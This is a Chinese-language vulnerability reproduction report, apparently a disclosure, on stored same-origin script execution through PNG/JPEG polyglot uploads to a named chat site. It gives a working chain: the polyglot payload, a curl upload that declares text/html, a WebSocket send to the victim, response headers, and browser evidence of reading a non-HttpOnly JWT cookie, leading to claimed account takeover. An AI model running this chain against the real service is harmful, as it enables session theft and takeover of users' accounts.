# 聊天媒体上传 MIME 混淆 → 同源存储型脚本执行（PNG/JPEG polyglot）

## 结论

上传端只校验「扩展名白名单 + 能否解码为图片」，把客户端声明的 Content-Type 原样存为 mimeType；
下载端用该 mimeType 回放 Content-Type 且 `Content-Disposition: inline`、无 `X-Content-Type-Options`、无 CSP。
合法 PNG/JPEG 尾接脚本 → 浏览器把整个响应当 HTML 文档解析 → 本域执行任意 JS。

## 前置条件

1. 任一可注册的普通账号（JWT）。站点开放短信注册即可建号，无需入金。
2. 第二个账号作为受害者（已登录，与攻击者互为好友）。
3. 请求需带三个头：`Authorization: <JWT>`、`token: <JWT>`、`tenant_id: <租户号>`。
4. 受害者会点开聊天附件（附件以 `<a href=downloadUrl target=_blank>` 渲染）。

## 复现步骤

### 1) 构造 polyglot 文件

合法 10x10 PNG（约 77 字节，可被解码）末尾追加换行 + 脚本：

    <合法PNG二进制>
    >
    <script>window.__TAILSCRIPT=1;document.title="PWNED";</script>
    <img src=x onerror="window.__IMG1=1">

JPEG 载体同样可行（已验证 mediaId=445，title=PWNEDJPG）。

### 2) 上传（文件名用白名单图片扩展名，part 声明 text/html）

    curl -sS -X POST 'https://<host>/chat/u/media/upload' \
      -H "Authorization: <A的JWT>" -H "token: <A的JWT>" -H 'tenant_id: 2' \
      -F 'file=@polyglot.png;filename=repro.png;type=text/html'

    200 {
      "mediaId":446,"mediaKind":"IMAGE","originalName":"repro.png",
      "mimeType":"text/html","sizeBytes":180,"width":10,"height":10,
      "downloadUrl":"/chat/u/media/446/download"
    }

判据：`mimeType` 等于客户端声明的 text/html（不是服务端推断的 image/png），
尺寸/字节数说明服务端只做了图片解码，没有重编码清洗。

### 3) 把 mediaId 挂到发给受害者的单聊消息

    WS wss://<host>/ws/chat?tenantId=2     (Cookie: token=<A的JWT>)
    {"req":"single.send","seq":1,"recipientTenantUserId":<B的uid>,
     "messageType":"IMAGE","clientMessageId":"c-1",
     "body":{"text":"x","mediaId":446}}
    → {"event":"chat.message","code":0,...}

权限模型：media 未挂消息前他人下载 403 `You do not have permission to access this media`；
挂上消息后接收方获得下载权。

### 4) 受害者侧下载

    GET /chat/u/media/446/download
    Authorization: <B的JWT> / token: <B的JWT> / tenant_id: 2

    HTTP/1.1 200 OK
    Content-Type: text/html
    Content-Disposition: inline; filename*=UTF-8''repro.png
    Content-Length: 180
    （无 X-Content-Type-Options、无 Content-Security-Policy）

响应体 = PNG 二进制 + 尾部 `<script>`。

### 5) 浏览器端判定（真执行）

headless Chromium 带受害者 cookie（`token=<B JWT>; domain=.bitxex.cloud`）导航该下载 URL：

    document.title      → "PWNED"
    window.__TAILSCRIPT → 1
    window.__IMG1       → 1
    document.querySelectorAll('script').length → 1
    document.cookie     → "token=eyJ..."（非 HttpOnly）
    fetch('/uc/u/user/infos',{credentials:'include'}) → 200 返回受害者本人资料

用读到的 JWT 作为 Authorization/token 头复用 → 账号接管。

## 阴性对照（已覆盖）

- `.svg` / `.svgz` / `.html` / `.txt` / `.gif` / `.png.html`：400 拒绝
  （`Only PNG, JPG, JPEG, BMP and WEBP images are supported` / `Invalid image content` / `GIF images is not supported`）。
- 纯 HTML 改名 .png：400 `Invalid image content` → 证明有真实图片解码，必须做 polyglot。
- 匿名上下文访问下载 URL：403。

## 失败常见原因

- 上传 400：扩展名不在白名单；或内容不能解码为图片（必须图头合法）。
- 上传报 IMAGE 但下载仍是 image/png：服务端重编码/重写了 mimeType，本条不成立。
- 浏览器直接下载而非渲染：响应带 `Content-Disposition: attachment`，或存在 `X-Content-Type-Options: nosniff`/CSP sandbox。
- 他人下载 403：media 还没挂到发给该用户的消息上。
- 只测 CDN 边缘：边缘与源站回源行为可能不同，两条路径都要核响应头（可用 `--resolve` 打源站 + Host 头）。